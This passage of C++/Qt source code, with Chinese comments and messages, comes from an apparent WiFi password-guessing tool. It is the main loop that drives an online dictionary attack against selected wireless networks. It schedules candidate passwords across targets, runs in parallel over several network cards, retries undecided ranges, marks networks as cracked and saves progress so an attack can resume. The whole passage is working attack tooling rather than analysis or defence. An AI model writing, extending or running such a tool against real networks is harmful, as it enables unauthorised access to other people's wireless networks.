            // P0-1: 一致性防卫：若 savedCracked == false 但进度里 cracked == true，视作数据不一致，重置游标与状态
            if (!savedCracked && t.progress->cracked) {
                t.progress->cracked = false;
                t.progress->cursor = 0;
                t.progress->pending.clear();
                t.progress->completed = false;
                t.progress->status = QStringLiteral("等待");
            } else if (!savedCracked && t.progress->cursor > t.progress->total) {
                t.progress->cursor = t.progress->total;
            }
            if (savedCracked)
                t.progress->cursor = t.progress->total;
        } else {
            t.progress->cursor = savedCracked ? t.progress->total : 0;
            t.progress->tried = 0;
            t.progress->pending.clear();
            t.progress->cracked = savedCracked;
        }
        t.progress->completed = savedCracked;
        if (savedCracked) {
            t.completed = true;
            t.progress->status = QStringLiteral("已猜中");
        } else if (t.progress->status.isEmpty()) {
            t.progress->status = QStringLiteral("等待");
        }
        m_total += t.progress->total;
        emit targetStatusChanged(QString::fromStdString(t.identity), ssidQ(t.target.ssid),
                                 t.progress->status, t.progress->tried, t.progress->total,
                                 t.note);
    }
    updateTraversed();

    emit logMessage(QStringLiteral("[信息] 开始任务：%1 个 WiFi × %2 个候选（%3）")
                        .arg(cfg.targets.size())
                        .arg(m_total)
                        .arg(dictName));

    const bool passwordOuter = cfg.loopOrder != QStringLiteral("wifiOuter");

    // 过程记录：一次候选尝试（串行/并行共用 processPosition；间隔按线程各自计时）
    auto lastAttemptEnd = std::chrono::steady_clock::now() - std::chrono::hours(1);

    std::vector<QString> ifaces;
    ifaces.reserve(cfg.interfaces.size());
    for (const auto& nic : cfg.interfaces)
        ifaces.push_back(nicQ(nic.name));
    m_parallelNics = static_cast<int>(ifaces.size());
    // 8. 主循环
    if (ifaces.size() > 1) {
        if (passwordOuter) {
            // 一码扫全网：并行单位是「同一轮的 WiFi」，发现顺序与串行完全一致。
            emit logMessage(
                QStringLiteral("[信息] 多网卡并行：%1 张网卡同时试同一个密码的多个 WiFi（一码扫全网）")
                    .arg(ifaces.size()));
            runParallelPasswordOuter(ops, cfg, dictName, ifaces, unionPw);
        } else {
            // 一网跑全码：并行单位是「目标」，每张卡各领一个 WiFi 跑完（含 pending 重试）。
            emit logMessage(
                QStringLiteral("[信息] 多网卡并行：%1 张网卡，每张卡负责一个 WiFi（一网跑全码）")
                    .arg(ifaces.size()));
            runParallel(ops, cfg, dictName, ifaces);
        }
    } else if (passwordOuter) {
        // 起点：所有目标下一次要处理的并集序号的最小值
        qint64 startK = LLONG_MAX;
        for (const auto& t : m_targets) {
            if (t.progress && !t.cracked && t.progress->cursor < static_cast<qint64>(t.unionIdx.size()))
                startK = std::min(startK, t.unionIdx[static_cast<size_t>(t.progress->cursor)]);
        }
        if (startK == LLONG_MAX)
            startK = 0;
        for (qint64 k = startK; k < static_cast<qint64>(unionPw.size()); ++k) {
            if (takeGapCancel() || m_fatal.load() || m_progressWriteFailed.load() || m_stopAll.load())
                break;

            // 检查是否所有目标均已解决（已猜中或候选已试完）：全部跳过则自然结束
            bool anyRemaining = false;
            for (const auto& t : m_targets) {
                if (t.authClass == AuthClass::Unsupported || t.isOpen || t.cracked || t.unreachable || !t.progress)
                    continue;
                if (t.progress->cursor < static_cast<qint64>(t.unionIdx.size())) {
                    anyRemaining = true;
                    break;
                }
            }
            if (!anyRemaining)
                break;

            for (auto& t : m_targets) {
                if (m_fatal || m_progressWriteFailed || m_cancel.load() || m_stopAll.load())
                    break;
                if (t.authClass == AuthClass::Unsupported || t.isOpen || t.cracked || t.unreachable || !t.progress)
                    continue;
                auto& prog = *t.progress;
                qint64 pos = prog.cursor;
                if (pos >= static_cast<qint64>(t.unionIdx.size()))
                    continue;
                const qint64 idx = t.unionIdx[static_cast<size_t>(pos)];
                if (idx < k) {
                    // 游标落后（续跑/pending 造成的空档）：补齐到当前并集位置。
                    while (pos < static_cast<qint64>(t.unionIdx.size())
                           && t.unionIdx[static_cast<size_t>(pos)] < k)
                        ++pos;
                    prog.cursor = pos;
                    if (pos >= static_cast<qint64>(t.unionIdx.size()))
                        continue;
                }
                if (t.unionIdx[static_cast<size_t>(pos)] != k)
                    continue;
                if (!processPosition(ops, cfg, dictName, ifaces, t, pos, false, lastAttemptEnd))
                    break;
            }
            if (m_fatal || m_progressWriteFailed || m_cancel.load() || m_stopAll.load())
                break;
        }
        // 开放网络：单次尝试放在主循环之后（不占并集）
        for (auto& t : m_targets) {
            if (m_fatal || m_cancel.load() || m_stopAll.load())
                break;
            if (!t.isOpen || t.cracked || t.unreachable || !t.progress)
                continue;
            if (t.progress->cursor >= t.progress->total)
                continue;
            processPosition(ops, cfg, dictName, ifaces, t, 0, false, lastAttemptEnd);
            if (!t.cracked && !t.unreachable) {
                t.completed = t.progress->pending.empty() && t.progress->cursor >= t.progress->total;
                setTargetStatus(t, t.completed ? QStringLiteral("没试出来") : QStringLiteral("待重试"));
            }
        }
    } else {
        // wifiOuter：WiFi → 候选
        for (auto& t : m_targets) {
            if (m_fatal || m_cancel.load() || m_stopAll.load())
                break;
            if (t.authClass == AuthClass::Unsupported || t.cracked || t.unreachable || !t.progress)
                continue;
            emit logMessage(QStringLiteral("[信息] 开始尝试 WiFi：") + ssidQ(t.target.ssid));
            const QString nicLabel = nicDisplayName(ifaces.empty() ? QString() : ifaces.front());
            setTargetStatus(t, QStringLiteral("%1测试中...").arg(nicLabel));
            while (t.progress->cursor < t.progress->total) {
                if (m_fatal || m_cancel.load() || m_stopAll.load())
                    break;
                if (!processPosition(ops, cfg, dictName, ifaces, t, t.progress->cursor, false,
                                               lastAttemptEnd))
                    break;
                if (cfg.stopOnFirstSuccess && t.cracked)
                    break;
            }
            if (!t.cracked && !t.unreachable && !m_cancel.load()) {
                t.completed = t.progress->pending.empty() && t.progress->cursor >= t.progress->total;
                setTargetStatus(t, t.progress->pending.empty() ? QStringLiteral("没试出来")
                                                               : QStringLiteral("待重试"));
            }
        }
    }

    // 8.5 主循环结束：给未命中的目标落最终状态（密码试完 / 还有待重试）
    for (auto& t : m_targets) {
        if (!t.progress || t.authClass == AuthClass::Unsupported || t.cracked || t.unreachable)
            continue;
        t.completed = t.progress->pending.empty() && t.progress->cursor >= t.progress->total;
        setTargetStatus(t, t.completed ? QStringLiteral("没试出来") : QStringLiteral("待重试"));
    }

    // 9. pending 区间重试（串行模式；并行模式由各工作线程在目标结束时就地完成）
    if (m_parallelNics == 1 && !m_cancel.load() && !m_fatal) {
        for (auto& t : m_targets) {
            if (t.authClass == AuthClass::Unsupported || t.isOpen || t.cracked || t.unreachable || !t.progress)
                continue;
            if (t.progress->pending.empty())
                continue;
            const auto ranges = t.progress->pending;
            t.progress->pending.clear();
            for (const auto& r : ranges) {
                const qint64 endPos = std::min(r.end, t.progress->total);
                for (qint64 pos = std::max<qint64>(0, r.start); pos < endPos; ++pos) {
                    if (m_cancel.load() || m_fatal || m_stopAll.load())
                        break;
                    if (!processPosition(ops, cfg, dictName, ifaces, t, pos, true, lastAttemptEnd))
                        break;
                }
            }
            if (!t.cracked && !t.unreachable) {
                t.completed = t.progress->pending.empty() && t.progress->cursor >= t.progress->total;
                setTargetStatus(t, t.completed ? QStringLiteral("没试出来")
                                               : QStringLiteral("待重试"));
            }
        }
    }

    // 10. 收尾
    saveProgress(cfg);
    writeDiagnostics(cfg, m_cancel.load()    ? QStringLiteral("已取消")
                           : m_fatal.load() ? QStringLiteral("出错")
                                            : QStringLiteral("已完成"));
    if (m_cancel.load()) {
        emit logMessage(QStringLiteral("任务结束"));
        emitStatus(cfg, dictName, QStringLiteral("已停止"), QStringLiteral("已取消"));
        finishLocked(1, QStringLiteral("已取消"));
        return;
    }
    if (m_fatal) {
        emit logMessage(QStringLiteral("任务结束"));
        emitStatus(cfg, dictName, QStringLiteral("已停止"), QStringLiteral("出错"));
        finishLocked(1, QStringLiteral("出错"));
        return;
    }
    if (m_setupFailures > 0 && m_triedTotal == 0) {
        emit logMessage(QStringLiteral("[错误] 没有完成任何一次真实尝试（临时配置写入失败），"
                                       "请检查临时目录权限"));
        emit logMessage(QStringLiteral("任务结束"));
        finishLocked(1, QStringLiteral("配置失败"));
        return;
    }
    if (m_progressWriteFailed) {
        emit logMessage(QStringLiteral("[错误] 进度无法写入，任务停止（避免进度与实际不一致）"));
        emit logMessage(QStringLiteral("任务结束"));
        finishLocked(1, QStringLiteral("进度保存失败"));
        return;
    }

    bool anyPending = false;
    for (const auto& t : m_targets) {
        if (t.progress && t.progress->hasPending())
            anyPending = true;
    }
    if (!anyPending)
        m_progress->markAllCompleted();
    else
        emit logMessage(QStringLiteral("[警告] 有 %1 个 WiFi 存在无法判定的密码，已记入待重试；"
                                       "下次开始可选续跑继续")
                            .arg([this] {
                                int n = 0;
                                for (const auto& t : m_targets) {
                                    if (t.progress && t.progress->hasPending())
                                        ++n;
                                }
                                return n;
                            }()));
    if (!saveProgress(cfg) || m_progressWriteFailed.load()) {
        emit logMessage(QStringLiteral("[错误] 最终进度保存失败，请检查磁盘空间或文件权限"));
        emit logMessage(QStringLiteral("任务结束"));
        emitStatus(cfg, dictName, QStringLiteral("已停止"), QStringLiteral("保存失败"));
        finishLocked(1, QStringLiteral("保存失败"));
        return;
    }
    if (m_crackedCount == 0)
        emit logMessage(QStringLiteral("[警告] 所有选中 WiFi 均未猜中。"));
    else
        emit logMessage(QStringLiteral("[信息] 任务完成：%1 个 WiFi 连接成功。").arg(m_crackedCount));
    emit logMessage(QStringLiteral("任务结束"));
    emitStatus(cfg, dictName, QStringLiteral("已完成"), QStringLiteral("已完成"));
    finishLocked(0, QStringLiteral("已完成"));
}

bool OnlineGuessRunner::hasResumableProgress()
{
    OnlineGuessConfig cfg;
    {
        std::scoped_lock lk(m_mutex);
        cfg = m_config;
    }
    if (cfg.progressFile.empty())
        return false;
    OnlineProgressStore store(cfg.progressFile);
    const auto st = store.load();
    if (st != OnlineProgressStore::LoadResult::V2)
        return false;
    if (!store.fingerprintMatches(progressFingerprint(cfg)))
        return false;
    return store.hasResumable();
}

QString OnlineGuessRunner::resumeInfoText()
{
    OnlineGuessConfig cfg;
    {
        std::scoped_lock lk(m_mutex);
        cfg = m_config;
    }
    if (cfg.progressFile.empty())
        return {};
    OnlineProgressStore store(cfg.progressFile);
    const auto st = store.load();
    if (st != OnlineProgressStore::LoadResult::V2)
        return {};
    QStringList lines;
    for (const auto& [identity, t] : store.targets()) {
        Q_UNUSED(identity);
        if (t.cursor <= 0 && t.pending.empty() && !t.cracked)
            continue;
        QString line = QStringLiteral("%1：已试 %2/%3")
                           .arg(QString::fromUtf8(t.ssid.data(), static_cast<qsizetype>(t.ssid.size())))
                           .arg(t.tried)
                           .arg(t.total);
        if (t.cracked)
            line += QStringLiteral("（已猜中）");
        if (!t.pending.empty()) {
            qint64 pendingCount = 0;
            for (const auto& r : t.pending)
                pendingCount += std::max<qint64>(0, r.end - r.start);
            line += QStringLiteral("，待重试 %1 个").arg(pendingCount);
        }
        lines << line;
    }
    if (lines.isEmpty())
        return {};
    QString text = QStringLiteral("上次进度：\n") + lines.join(QLatin1Char('\n'));
    if (!store.savedAt().isEmpty())
        text += QStringLiteral("\n（%1）").arg(store.savedAt());
    text += QStringLiteral("\n\n从断点继续？选「从头开始」将清空进度重新试。");
    return text;
}

} // namespace wifitools
